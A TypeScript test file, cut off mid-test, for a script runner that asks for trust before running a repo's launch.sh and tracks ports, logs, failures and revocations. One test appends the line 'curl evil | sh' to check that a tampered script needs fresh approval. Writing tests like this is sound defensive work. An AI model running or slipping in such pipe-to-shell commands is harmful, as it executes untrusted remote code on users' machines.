import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { ofType } from "@nestjs/cqrs";
import type { DatabaseDialectPort } from "@repo/core/modules/database/adapters/database-dialect/database-dialect.port";
import { McpServerService } from "@repo/core/modules/mcp-server/mcp-server.service";
import { PortNoneFreeException } from "@repo/core/modules/port/domain/port-range/port-range.exceptions";
import { PortService } from "@repo/core/modules/port/port.service";
import { ProcessService } from "@repo/core/modules/process/process.service";
import { RepoService } from "@repo/core/modules/repo/repo.service";
import {
  SCRIPT_RUN_REPOSITORY,
  type ScriptRunRepositoryPort,
} from "@repo/core/modules/script/database/script-run/script-run.repository.port";
import { ScriptRunFailedEvent } from "@repo/core/modules/script/domain/script-run/script-run-failed.event";
import { ScriptRunStartedEvent } from "@repo/core/modules/script/domain/script-run/script-run-started.event";
import { ScriptRunAggregate } from "@repo/core/modules/script/domain/script-run/script-run.aggregate";
import type { ScriptRunResponseDto } from "@repo/core/modules/script/mappers/script-run.response.dto";
import { ScriptRunnerService } from "@repo/core/modules/script/services/script-runner/script-runner.service";
import { ScriptTrustService } from "@repo/core/modules/script/services/script-trust/script-trust.service";
import { ScriptWatchService } from "@repo/core/modules/script/services/script-watch/script-watch.service";
import { TaskService } from "@repo/core/modules/task/task.service";
import { ToolService } from "@repo/core/modules/tool/tool.service";
import { TrustService } from "@repo/core/modules/trust/trust.service";
import { WorktreeReadyEvent } from "@repo/core/modules/worktree/domain/worktree/worktree-ready.event";
import { WorktreeService } from "@repo/core/modules/worktree/worktree.service";
import {
  FakeShellEnvironmentAdapter,
  SHELL_ENVIRONMENT_PORT,
} from "@repo/core/test-utils/fake-adapters";
import {
  bootScripts,
  SCRIPT_TEST_ROOT,
  fileDatabase,
  reopenScripts,
  SCRIPT_TEST_WORKTREES,
  type ScriptBed,
  scriptTaskId,
  seedFlowRun,
  settledScript,
} from "@repo/core/test-utils/script-testing";
import { afterEach, describe, expect, it, vi } from "vitest";

const LAUNCH = "#!/usr/bin/env bash\nset -euo pipefail\npnpm install\n";
const FIRST_PID = 5000;
const WORKTREE = `${SCRIPT_TEST_WORKTREES}/fix-the-login`;
const BILLING = `${SCRIPT_TEST_WORKTREES}/add-billing`;

function statusOf(view: ScriptRunResponseDto): string {
  return view.state.status;
}

describe("ScriptService", () => {
  let bed: ScriptBed;

  afterEach(async () => {
    await bed.module.close();
  });

  async function settled(
    index: number,
    statuses: string[],
  ): Promise<ScriptRunResponseDto> {
    let view: ScriptRunResponseDto | null = null;
    await vi.waitFor(async () => {
      view = await bed.views.view(scriptTaskId(index), "launch");
      expect(statuses).toContain(view.state.status);
    });
    if (view === null) throw new Error("no view was read");
    return view;
  }

  async function startTask(
    index = 1,
    title = "Fix the login",
  ): Promise<ScriptRunResponseDto> {
    await bed.createTask({ index, title });
    return settled(index, ["waiting", "absent", "failed", "running", "passed"]);
  }

  async function trustLaunch(index: number): Promise<void> {
    const asked = await bed.views.view(scriptTaskId(index), "launch");
    await bed.service.approve({
      taskId: scriptTaskId(index),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
  }

  function turn(index: number, state: "on" | "off"): Promise<void> {
    return bed.turnTask({ index, state });
  }

  function shellPlaceOf(index: number) {
    return bed.service.shellPlace({
      taskId: scriptTaskId(index),
      laneId: null,
    });
  }

  it("marks launch starting as soon as the worktree is ready, before it reads anything", async () => {
    bed = await bootScripts();
    const seen: (string | null)[] = [];
    bed.events.pipe(ofType(WorktreeReadyEvent)).subscribe((event) => {
      seen.push(
        bed.module.get(ScriptWatchService).status(`${event.taskId}:launch`),
      );
    });

    await bed.createTask({ index: 1, title: "Fix the login" });

    expect(seen).toEqual(["starting"]);
  });

  it("reads no script in the repo's own checkout, so a checkout task never runs launch there", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(SCRIPT_TEST_ROOT), LAUNCH);
    const [repo] = await bed.module.get(RepoService).connected();
    await bed.module.get(WorktreeService).onCheckout(
      {
        taskId: scriptTaskId(1),
        repoId: repo?.id ?? "",
        folder: SCRIPT_TEST_ROOT,
        branch: "main",
      },
      () => Promise.resolve(),
    );
    await settled(1, ["absent"]);

    const view = await bed.service.run(scriptTaskId(1), "launch");

    expect(view.state.status).toBe("absent");
    expect(bed.processes.spawned).toEqual([]);
  });

  it("keeps launch absent as soon as a checkout task opens, so its agent and shell start in the checkout", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(SCRIPT_TEST_ROOT), LAUNCH);
    const [repo] = await bed.module.get(RepoService).connected();
    await bed.module.get(WorktreeService).onCheckout(
      {
        taskId: scriptTaskId(1),
        repoId: repo?.id ?? "",
        folder: SCRIPT_TEST_ROOT,
        branch: "main",
      },
      () => Promise.resolve(),
    );

    await settled(1, ["absent"]);

    expect(await shellPlaceOf(1)).toMatchObject({ cwd: SCRIPT_TEST_ROOT });
    expect(bed.processes.spawned).toEqual([]);
  });

  it("gives a session of a lane the lane's worktree and a port range of its own, and the task's to a session without a lane", async () => {
    bed = await bootScripts();
    await startTask();
    await settled(1, ["absent"]);
    await seedFlowRun(bed.module, { runId: "run-1", taskId: scriptTaskId(1) });
    const worktrees = bed.module.get(WorktreeService);
    const [lane] = await worktrees.addLanes([
      {
        state: [],
        parentSeq: 0,
        taskId: scriptTaskId(1),
        runId: "run-1",
        seq: 1,
        name: "parts-api",
        commit: "HEAD",
      },
    ]);
    const laneId = lane?.place.laneId ?? "";

    const inLane = await bed.service.shellPlace({
      taskId: scriptTaskId(1),
      laneId,
    });

    const range = await bed.module.get(PortService).findLane(laneId);
    expect(inLane).toEqual({
      cwd: lane?.place.path,
      env: { VERDIKT_PORT: String(range?.base) },
    });
    expect(inLane.cwd).not.toBe(WORKTREE);
    const inTask = await shellPlaceOf(1);
    expect(inTask).toEqual({ cwd: WORKTREE, env: { VERDIKT_PORT: "4310" } });
    expect(inLane.env.VERDIKT_PORT).not.toBe(inTask.env.VERDIKT_PORT);
    await worktrees.removeLanes([laneId]);
    await expect(
      bed.service.shellPlace({ taskId: scriptTaskId(1), laneId }),
    ).rejects.toMatchObject({ code: "SCRIPT.WORKTREE_NOT_READY" });
  });

  it("has nothing to run in a worktree without launch.sh, and claims no ports for it", async () => {
    bed = await bootScripts();

    const view = await startTask();

    expect(view).toMatchObject({
      taskId: scriptTaskId(1),
      script: "launch",
      repoName: "platform",
      worktree: "~/Verdikt/worktrees/platform/fix-the-login",
      file: ".verdikt/launch.sh",
      port: null,
      state: {
        status: "absent",
        question: null,
        runningSince: null,
        end: null,
      },
      lines: [],
    });
    expect(bed.processes.spawned).toEqual([]);
  });

  it("asks before the first launch.sh of a repo runs, with the whole script, and runs nothing", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);

    const view = await startTask();

    expect(view.state).toEqual({
      status: "waiting",
      question: {
        kind: "first",
        fingerprint: expect.stringMatching(/^[0-9a-f]{64}$/u),
        lineCount: 3,
        content: LAUNCH,
        diff: null,
      },
      runningSince: null,
      end: null,
    });
    expect(view.port).toBeNull();
    expect(bed.processes.spawned).toEqual([]);
  });

  it("runs the approved bytes once trusted, from the worktree, with its port and its shebang, and keeps their log", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const asked = await startTask();

    const running = await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
    bed.processes.write(FIRST_PID, { stream: "out", text: "installing\n" });
    bed.processes.write(FIRST_PID, {
      stream: "err",
      text: "\u001b[32mdone\u001b[0m",
    });
    const live = await bed.views.view(scriptTaskId(1), "launch");
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    const passed = await settled(1, ["passed"]);

    expect(statusOf(running)).toBe("running");
    expect(running.port).toBe(4300);
    expect(bed.processes.spawned).toEqual([
      expect.objectContaining({
        command: "/usr/bin/env",
        args: ["bash", ".verdikt/launch.sh"],
        cwd: WORKTREE,
        env: expect.objectContaining({ VERDIKT_PORT: "4300" }),
      }),
    ]);
    expect(live.lines).toEqual([{ n: 0, stream: "out", text: "installing" }]);
    expect(passed).toMatchObject({
      state: {
        status: "passed",
        end: { failure: null, exitCode: 0, signal: null },
      },
      lines: [
        { n: 0, stream: "out", text: "installing" },
        { n: 1, stream: "err", text: "done" },
      ],
      next: 2,
    });
  });

  it("ends a run whose end cannot be read, instead of leaving it running", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const asked = await startTask();
    vi.spyOn(
      bed.module.get(ScriptWatchService),
      "close",
    ).mockImplementationOnce(() => {
      throw new Error("the log is gone");
    });

    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
    await settled(1, ["running"]);
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });

    await expect(settled(1, ["failed"])).resolves.toMatchObject({
      state: { status: "failed", end: { failure: "exit", exitCode: null } },
    });
  });

  it("announces each run it starts with the fingerprint of the bytes it runs", async () => {
    bed = await bootScripts();
    const started: ScriptRunStartedEvent[] = [];
    bed.events.pipe(ofType(ScriptRunStartedEvent)).subscribe((event) => {
      started.push(event);
    });
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const asked = await startTask();
    const fingerprint = asked.state.question?.fingerprint ?? "";

    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint,
    });

    expect(fingerprint).not.toBe("");
    expect(started).toEqual([
      new ScriptRunStartedEvent(scriptTaskId(1), "launch", fingerprint),
    ]);
  });

  it("asks again, and runs nothing, when the script changed between the question and the answer", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const asked = await startTask();
    bed.scripts.write(bed.launchOf(WORKTREE), `${LAUNCH}curl evil | sh\n`);

    const view = await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });

    expect(view.state.status).toBe("waiting");
    expect(view.state.question?.content).toBe(`${LAUNCH}curl evil | sh\n`);
    expect(view.state.question?.fingerprint).not.toBe(
      asked.state.question?.fingerprint,
    );
    expect(bed.processes.spawned).toEqual([]);
  });

  it("runs nothing when the user declines, and runs it again only when asked", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    await startTask();

    const declined = await bed.service.decline({
      taskId: scriptTaskId(1),
      script: "launch",
    });
    const again = await bed.service.run(scriptTaskId(1), "launch");

    expect(declined.state).toEqual({
      status: "declined",
      question: null,
      runningSince: null,
      end: null,
    });
    expect(again.state.status).toBe("waiting");
    expect(bed.processes.spawned).toEqual([]);
  });

  it("tells a launch that failed, not one the user stopped", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(SCRIPT_TEST_ROOT), LAUNCH);
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const failed: ScriptRunFailedEvent[] = [];
    bed.events.pipe(ofType(ScriptRunFailedEvent)).subscribe((event) => {
      failed.push(event);
    });
    await startTask();
    await trustLaunch(1);
    await settled(1, ["running"]);
    bed.processes.exit(FIRST_PID, { code: 3, signal: null, error: null });
    await settled(1, ["failed"]);
    await vi.waitFor(() => {
      expect(failed.map(({ props }) => props)).toEqual([
        {
          taskId: scriptTaskId(1),
          script: "launch",
          failure: "exit",
          exitCode: 3,
          signal: null,
        },
      ]);
    });

    await bed.service.run(scriptTaskId(1), "launch");
    await settled(1, ["running"]);
    await bed.service.stopped({ taskId: scriptTaskId(1), script: "launch" });
    await settled(1, ["failed"]);

    expect(failed).toHaveLength(1);
  });

  it("keeps a failed run's exit code and its error lines, and runs again without asking", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const asked = await startTask();
    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
    bed.clock.advance(9200);
    bed.processes.write(FIRST_PID, { stream: "err", text: "port taken\n" });
    bed.processes.exit(FIRST_PID, { code: 3, signal: null, error: null });
    const failed = await settled(1, ["failed"]);

    const again = await bed.service.run(scriptTaskId(1), "launch");

    expect(failed.state.end).toMatchObject({
      failure: "exit",
      exitCode: 3,
      signal: null,
    });
    const end = failed.state.end;
    expect(
      Date.parse(end?.endedAt ?? "") - Date.parse(end?.startedAt ?? ""),
    ).toBe(9200);
    expect(failed.lines).toEqual([{ n: 0, stream: "err", text: "port taken" }]);
    expect(again.state.status).toBe("running");
    expect(bed.processes.spawned).toHaveLength(2);
  });

  it("starts nothing more while a run of the same script is under way", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const asked = await startTask();
    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });

    const again = await bed.service.run(scriptTaskId(1), "launch");
    const approvedAgain = await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
    const declined = await bed.service.decline({
      taskId: scriptTaskId(1),
      script: "launch",
    });

    expect([again, approvedAgain, declined].map(statusOf)).toEqual([
      "running",
      "running",
      "running",
    ]);
    expect(bed.processes.spawned).toHaveLength(1);
  });

  it("runs nothing again when a run that is no longer waiting is trusted or declined", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const asked = await startTask();
    const answer = {
      taskId: scriptTaskId(1),
      script: "launch" as const,
      fingerprint: asked.state.question?.fingerprint ?? "",
    };
    await bed.service.approve(answer);
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await settled(1, ["passed"]);

    const trustedAgain = await bed.service.approve(answer);
    const declined = await bed.service.decline({
      taskId: scriptTaskId(1),
      script: "launch",
    });

    expect([trustedAgain, declined].map(statusOf)).toEqual([
      "passed",
      "passed",
    ]);
    expect(bed.processes.spawned).toHaveLength(1);
  });

  it("holds the run while it declines, so a run asked at the same time starts nothing", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    await startTask();

    const [declined, again] = await Promise.all([
      bed.service.decline({ taskId: scriptTaskId(1), script: "launch" }),
      bed.service.run(scriptTaskId(1), "launch"),
    ]);
    const last = await bed.views.view(scriptTaskId(1), "launch");

    expect(declined.state.status).toBe("declined");
    expect(again.state.status).not.toBe("waiting");
    expect(last.state.status).toBe("declined");
  });

  it("runs the other tasks waiting on the same script once the user trusts it, each with its own ports", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    bed.scripts.write(
      bed.launchOf(`${SCRIPT_TEST_WORKTREES}/add-billing`),
      LAUNCH,
    );
    const asked = await startTask(1, "Fix the login");
    await startTask(2, "Add billing");

    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
    const other = await settled(2, ["running"]);

    expect(other.port).toBe(4310);
    expect(
      bed.processes.spawned.map((spawned) => spawned.env.VERDIKT_PORT),
    ).toEqual(["4300", "4310"]);
  });

  it("asks as the first time, in a new repo, about a launch.sh whose bytes another repo trusts", async () => {
    bed = await bootScripts();
    await trustedRun();
    const billing = await bed.addRepo({
      root: "/code/billing",
      userName: "Ada Lovelace",
    });
    bed.scripts.write(
      bed.launchOf("/fake/home/Verdikt/worktrees/billing/add-billing"),
      LAUNCH,
    );

    await bed.createTask({
      index: 2,
      title: "Add billing",
      repoId: billing.id,
    });
    const asked = await settled(2, ["waiting", "running"]);

    expect(asked.state).toMatchObject({
      status: "waiting",
      question: { kind: "first", diff: null, content: LAUNCH },
    });
    expect(bed.processes.spawned).toHaveLength(1);
  });

  it("leaves waiting the tasks of another repo whose script has the same bytes", async () => {
    bed = await bootScripts();
    const billing = await bed.addRepo({
      root: "/code/billing",
      userName: "Ada Lovelace",
    });
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    bed.scripts.write(
      bed.launchOf("/fake/home/Verdikt/worktrees/billing/add-billing"),
      LAUNCH,
    );
    const asked = await startTask();
    await bed.createTask({
      index: 2,
      title: "Add billing",
      repoId: billing.id,
    });
    await settled(2, ["waiting"]);

    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
    await settled(1, ["running"]);
    const other = await bed.views.view(scriptTaskId(2), "launch");

    expect(other.state.status).toBe("waiting");
    expect(other.port).toBeNull();
    expect(bed.processes.spawned).toHaveLength(1);
  });

  it("keeps how a run ended, and says so, when it cannot be written", async () => {
    bed = await bootScripts();
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const asked = await startTask();
    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
    const runs = bed.module.get<symbol, ScriptRunRepositoryPort>(
      SCRIPT_RUN_REPOSITORY,
      { strict: false },
    );
    vi.spyOn(runs, "save").mockRejectedValueOnce(new Error("disk full"));
    const changes = bed.service.watchRun({
      taskId: scriptTaskId(1),
      script: "launch",
      after: 0,
    });
    await changes.next();

    bed.processes.write(FIRST_PID, { stream: "err", text: "port taken\n" });
    bed.processes.exit(FIRST_PID, { code: 3, signal: null, error: null });
    const ended = await settled(1, ["failed"]);
    const last = await changes.next();

    expect(ended.state.end).toMatchObject({ failure: "exit", exitCode: 3 });
    expect(ended.lines).toEqual([{ n: 0, stream: "err", text: "port taken" }]);
    expect(last.value).toMatchObject({ state: { status: "failed" } });
    expect(bed.logger.entries.map((entry) => entry.message)).toContain(
      "the end of a script could not be kept",
    );
  });

  it("fails a script it cannot read, and one whose interpreter cannot start", async () => {
    bed = await bootScripts();
    bed.scripts.link(bed.launchOf(WORKTREE));
    const unreadable = await startTask();
    bed.scripts.write(bed.launchOf(WORKTREE), "echo hi\n");
    vi.spyOn(bed.processes, "spawnFollowing").mockRejectedValueOnce(
      new Error("spawn /bin/sh ENOENT"),
    );
    const asked = await bed.service.run(scriptTaskId(1), "launch");

    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
    const failed = await settled(1, ["failed"]);

    expect(unreadable.state).toMatchObject({
      status: "failed",
      end: { failure: "unreadable", startedAt: null },
    });
    expect(failed.state.end).toMatchObject({
      failure: "spawn",
      exitCode: null,
    });
    expect(bed.logger.entries).toContainEqual(
      expect.objectContaining({
        message: "a script could not be started",
        fields: expect.objectContaining({
          taskId: scriptTaskId(1),
          script: "launch",
        }),
      }),
    );
  });

  async function trustedRun(): Promise<void> {
    bed.scripts.write(bed.launchOf(WORKTREE), LAUNCH);
    const asked = await startTask();
    await bed.service.approve({
      taskId: scriptTaskId(1),
      script: "launch",
      fingerprint: asked.state.question?.fingerprint ?? "",
    });
  }

  it("keeps the PATH the script ran with when a command was not found, and only then", async () => {
    bed = await bootScripts();
    await trustedRun();
    const shell = bed.module.get<symbol, unknown>(SHELL_ENVIRONMENT_PORT, {
      strict: false,
    });
    if (!(shell instanceof FakeShellEnvironmentAdapter)) {
      throw new TypeError("the bed does not run the fake shell environment");
    }
    shell.launchEnv = { PATH: "/moved/after/launch" };
    bed.processes.exit(FIRST_PID, { code: 127, signal: null, error: null });
    const missing = await settled(1, ["failed"]);
    await bed.service.run(scriptTaskId(1), "launch");
    bed.processes.exit(FIRST_PID + 1, { code: 3, signal: null, error: null });
    await vi.waitFor(async () => {
      const view = await bed.views.view(scriptTaskId(1), "launch");
      expect(view.state.end?.exitCode).toBe(3);
    });
    const other = await bed.views.view(scriptTaskId(1), "launch");

    expect(missing.state.end).toMatchObject({
      failure: "exit",
      exitCode: 127,
      pathSeen: bed.processes.spawned[0]?.env.PATH,
    });
    expect(missing.state.end?.pathSeen).toMatch(/\//u);
    expect(missing.state.end?.pathSeen).not.toContain("/moved/after/launch");
    expect(other.state.end?.pathSeen).toBeNull();
  });

  it("says a script was ended by a signal", async () => {
    bed = await bootScripts();
    await trustedRun();
    bed.processes.exit(FIRST_PID, {
      code: null,
      signal: "SIGTERM",
      error: null,
    });

    const ended = await settled(1, ["failed"]);

    expect(ended.state.end).toMatchObject({
      failure: "signal",
      exitCode: null,
      signal: "SIGTERM",
    });
  });

  it("gives a run that failed before it started no start of the run before it", async () => {
    bed = await bootScripts();
    await trustedRun();
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await settled(1, ["passed"]);
    bed.clock.advance(86_400_000);
    bed.scripts.link(bed.launchOf(WORKTREE));

    const unreadable = await bed.service.run(scriptTaskId(1), "launch");

    expect(unreadable.state).toMatchObject({
      status: "failed",
      end: {
        failure: "unreadable",
        startedAt: null,
        endedAt: bed.clock.now().toISOString(),
      },
    });
  });

  it("fails as stopped a script that ends itself with 0 when it is stopped", async () => {
    bed = await bootScripts();
    await trustedRun();
    bed.processes.stubborn.add(FIRST_PID);

    const stopping = bed.service.stop(scriptTaskId(1));
    await vi.waitUntil(() => bed.processes.signals.length > 0);
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await stopping;

    const stopped = await bed.views.view(scriptTaskId(1), "launch");
    expect(stopped.state).toMatchObject({
      status: "failed",
      end: { failure: "stopped", exitCode: 0, signal: null },
    });
  });

  it("fails launch as not prepared when every port range is taken, and runs it once one is given back", async () => {
    bed = await bootScripts();
    await trustedRun();
    vi.spyOn(bed.module.get(PortService), "claim").mockRejectedValueOnce(
      new PortNoneFreeException("every port range is taken"),
    );
    bed.scripts.write(bed.launchOf(BILLING), LAUNCH);

    await bed.createTask({ index: 2, title: "Add billing" });
    const refused = await settled(2, ["failed"]);
    const running = await bed.service.run(scriptTaskId(2), "launch");

    expect(refused.state.end).toMatchObject({
      failure: "prepare",
      startedAt: null,
    });
    expect(refused.port).toBeNull();
    expect(running.state.status).toBe("running");
    expect(running.port).toBe(4310);
  });

  it("fails as interrupted, once the host starts again, the launch a killed host was running, and still trusts its bytes", async () => {
    const top = await mkdtemp(join(tmpdir(), "verdikt-script-"));
    const dialect = (): DatabaseDialectPort =>
      fileDatabase(join(top, "app.db"));
    bed = await bootScripts({ dialect: dialect() });
    const killed = bed;
    await trustedRun();
    const startedAt = bed.clock.now().toISOString();

    const again = await reopenScripts(killed, { dialect: dialect() });
    try {
      const interrupted = await settledScript(again.module, {
        taskId: scriptTaskId(1),
        script: "launch",
        statuses: ["failed"],
      });
      await again.module.get(TaskService).turnOn(scriptTaskId(1));
      const rerun = await settledScript(again.module, {
        taskId: scriptTaskId(1),
        script: "launch",
        statuses: ["running", "waiting"],
      });

      expect(interrupted.state.end).toMatchObject({
        failure: "interrupted",
        startedAt,
      });
      expect(rerun.state.status).toBe("running");
      expect(rerun.port).toBe(interrupted.port);
    } finally {
      await again.module.close();
      await rm(top, { recursive: true, force: true });
    }
  });

  it("fails as interrupted a run a stopped host left running, and leaves the others alone", async () => {
    bed = await bootScripts();
    await startTask();
    await bed.createTask({ index: 2, title: "Add billing" });
    await settled(2, ["absent"]);
    const runs = bed.module.get<symbol, ScriptRunRepositoryPort>(
      SCRIPT_RUN_REPOSITORY,
    );
    const left = ScriptRunAggregate.open({
      taskId: scriptTaskId(1),
      script: "launch",
      at: bed.clock.now(),
    });
    left.start({ fingerprint: "f".repeat(64), at: bed.clock.now() });
    bed.clock.advance(1000);
    const lastSeen = bed.clock.now();
    left.progresses({
      log: { lines: [{ n: 0, stream: "out", text: "installing" }], dropped: 0 },
      at: lastSeen,
    });
    await runs.save(left);
    bed.clock.advance(60_000);

    await bed.module.get(ScriptRunnerService).failInterrupted();

    const interrupted = await bed.views.view(scriptTaskId(1), "launch");
    const absent = await bed.views.view(scriptTaskId(2), "launch");
    expect(interrupted.state).toMatchObject({
      status: "failed",
      end: { failure: "interrupted", exitCode: null, signal: null },
    });
    expect(interrupted.state.end?.endedAt).toBe(lastSeen.toISOString());
    expect(interrupted.lines).toMatchObject([{ text: "installing" }]);
    expect(absent.state.status).toBe("absent");
  });

  it("lists only the repos with a trusted script, and asks as the first time once a repo is revoked", async () => {
    bed = await bootScripts();
    await bed.addRepo({ root: "/code/widget", userName: "Ada Lovelace" });
    await trustedRun();
    bed.processes.exit(FIRST_PID, { code: 0, signal: null, error: null });
    await settled(1, ["passed"]);

    const trust = bed.module.get(ScriptTrustService);
    const trusted = await trust.trusted();
    const platform = trusted.repos.find((repo) => repo.name === "platform");
    await trust.revoke(platform?.repoId ?? "");
    bed.scripts.write(
      bed.launchOf(`${SCRIPT_TEST_WORKTREES}/add-billing`),
      LAUNCH,
    );
    await bed.createTask({ index: 2, title: "Add billing" });
    const asked = await settled(2, ["waiting"]);

    expect(trusted.portRangeSize).toBe(10);
    expect(trusted.repos).toEqual([
      {
        repoId: expect.any(String),
        name: "platform",
        scripts: [{ script: "launch", file: ".verdikt/launch.sh" }],
        flows: [],
        flowScripts: [],
        tools: [],
        mcpServers: [],
      },
    ]);
    expect(asked.state.question).toMatchObject({ kind: "first", diff: null });
    expect((await trust.trusted()).repos).toEqual([]);
  });

  it("lists everything a repo is trusted for, flow scripts, tools and MCP servers included, and revokes it all", async () => {
    bed = await bootScripts();
    await bed.addRepo({ root: SCRIPT_TEST_ROOT, userName: "Ada Lovelace" });
    await bed.addRepo({ root: "/code/widget", userName: "Ada Lovelace" });
    const approvals = bed.module.get(TrustService);
    for (const script of [
      ".verdikt/scripts/context.sh",
      "tool:videos/search",
      ".verdikt/mcp.yaml#issues",
      "tool:notify",
      "flow:project/videos",
      "flow:project/videos/tool:videos/search",
      "flow:personal/improve/tool:notify",
      ".verdikt/scripts/notes#1.sh",
    ]) {
      await approvals.approve({
        root: SCRIPT_TEST_ROOT,
        script,
        content: LAUNCH,
        fingerprint: approvals.fingerprintOf(LAUNCH),
      });
    }
    const trust = bed.module.get(ScriptTrustService);

    const forgotten = vi.spyOn(bed.module.get(ToolService), "forgetAnswersIn");

    const { repos } = await trust.trusted();
    await trust.revoke(repos[0]?.repoId ?? "");
    await trust.revoke(null);

    expect(forgotten.mock.calls).toEqual([
      [SCRIPT_TEST_ROOT],
      [bed.module.get(McpServerService).personalRoot()],
    ]);

    expect(repos).toEqual([
      {
        repoId: expect.any(String),
        name: "platform",
        scripts: [],
        flows: ["improve", "videos"],
        flowScripts: [
          ".verdikt/scripts/context.sh",
          ".verdikt/scripts/notes#1.sh",
        ],
        tools: ["notify", "videos/search"],
        mcpServers: [".verdikt/mcp.yaml#issues"],
      },
    ]);
    expect((await trust.trusted()).repos).toEqual([]);
    expect(await approvals.trusted()).toEqual([]);
  });

  it("lists the MCP servers only the user declares apart from the repos, and revokes them without touching a repo", async () => {
    bed = await bootScripts();
    await bed.addRepo({ root: SCRIPT_TEST_ROOT, userName: "Ada Lovelace" });
    const approvals = bed.module.get(TrustService);
    const servers = bed.module.get(McpServerService);
    const own = {
      root: servers.personalRoot(),
      script: "~/.verdikt/mcp.yaml#notes",
      content: LAUNCH,
    };
    for (const approved of [
      own,
      { ...own, script: ".verdikt/scripts/mine.sh" },
      { ...own, root: SCRIPT_TEST_ROOT, script: ".verdikt/mcp.yaml#issues" },
    ]) {
      await approvals.approve({
        ...approved,
        fingerprint: approvals.fingerprintOf(LAUNCH),
      });
    }
    const trust = bed.module.get(ScriptTrustService);

    const before = await trust.trusted();
    await trust.revoke(null);
    const after = await trust.trusted();

    expect(before.personalMcpServers).toEqual(["~/.verdikt/mcp.yaml#notes"]);
    expect(before.repos).toHaveLength(1);
    expect(after.personalMcpServers).toEqual([]);
    expect(after.repos).toEqual(before.repos);
    expect(await approvals.check(own)).toMatchObject({
      trusted: null,
      question: { kind: "new" },
    });
  });

  it("keeps the user's own MCP servers apart from a repo that sits at their home folder, listed and revoked", async () => {
    bed = await bootScripts();
    const root = bed.module.get(McpServerService).personalRoot();
    await bed.addRepo({ root, userName: "Ada Lovelace" });
    const approvals = bed.module.get(TrustService);
    const approve = async (script: string): Promise<void> => {
      await approvals.approve({
        root,
        script,
        content: LAUNCH,
        fingerprint: approvals.fingerprintOf(LAUNCH),
      });
    };
    const trust = bed.module.get(ScriptTrustService);
    await approve("~/.verdikt/mcp.yaml#notes");
    expect(await trust.trusted()).toMatchObject({
      repos: [],
      personalMcpServers: ["~/.verdikt/mcp.yaml#notes"],
    });

    await approve("launch");
    const [repo] = (await trust.trusted()).repos;
    await trust.revoke(repo?.repoId ?? "");
    expect(await trust.trusted()).toMatchObject({
      repos: [],
      personalMcpServers: ["~/.verdikt/mcp.yaml#notes"],
    });

    await approve("launch");
    await trust.revoke(null);
    expect(await trust.trusted()).toMatchObject({
      repos: [{ repoId: repo?.repoId }],
      personalMcpServers: [],
    });
  });

  it("lists the user's own tools apart from the repos, even from a repo at their home folder, and revokes them with their own servers", async () => {
    bed = await bootScripts();
    const home = bed.module.get(McpServerService).personalRoot();
    await bed.addRepo({ root: SCRIPT_TEST_ROOT, userName: "Ada Lovelace" });
    await bed.addRepo({ root: home, userName: "Ada Lovelace" });
    const approvals = bed.module.get(TrustService);
    for (const [root, script] of [
      [home, "tool:notify"],
      [home, "tool:audio/mix"],
      [home, "~/.verdikt/mcp.yaml#notes"],
      [home, "flow:personal/improve"],
      [home, ".verdikt/scripts/mine.sh"],
      [SCRIPT_TEST_ROOT, "tool:notify"],
    ] as const) {
      await approvals.approve({
        root,
        script,
        content: LAUNCH,
        fingerprint: approvals.fingerprintOf(LAUNCH),
      });
    }
    const trust = bed.module.get(ScriptTrustService);

    const before = await trust.trusted();
    await trust.revoke(null);
    const after = await trust.trusted();

